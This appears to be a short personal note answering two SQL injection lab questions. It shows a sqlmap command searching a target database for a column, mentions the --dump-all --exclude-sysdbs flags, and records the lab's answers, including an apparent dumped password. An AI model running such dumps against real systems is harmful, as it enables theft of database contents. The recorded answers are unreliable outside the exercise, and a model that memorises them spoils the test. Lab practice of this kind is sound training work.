---
order: 5
---

We have two questions in this section, let's go with first one 

![[Pasted image 20261206030259.png]]

I think it can be done using 

```bash
sqlmap -u "http://example.com/?id=1" --search -C "style"
```

![[Pasted image 20261206031124.png]]

the answer is: <span style="color:yellow; font-size:20px;">PARAMETER_STYLE</span> 













![[Pasted image 20261206031303.png]]

We can use <span style="color: red; font-weight:bold;">--dump-all --exclude-sysdbs</span> 

![[Pasted image 20261206033917.png]]

the answer is: <span style="color:yellow; font-size:20px;">Enizoom1609</span> 
